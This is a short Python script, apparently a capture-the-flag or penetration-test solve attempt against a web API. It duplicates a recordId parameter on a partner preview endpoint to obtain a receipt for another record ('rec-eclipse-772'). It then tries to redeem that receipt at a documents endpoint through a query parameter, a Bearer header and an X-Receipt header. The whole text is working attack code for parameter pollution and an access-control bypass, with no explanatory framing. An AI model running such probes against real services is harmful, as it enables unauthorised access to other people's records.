from lib import *
s=sess()
P='/api/partners/atlas/preview'
t=req(s,'GET',P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
for name,kw in [('param',dict(params={'receipt':t})),('bearer',dict(headers={'Authorization':'Bearer '+t})),('xreceipt',dict(headers={'X-Receipt':t})),('none',{})]:
    r=req(s,'GET','/api/documents/redeem',**kw); print(name,r.status_code,r.text)
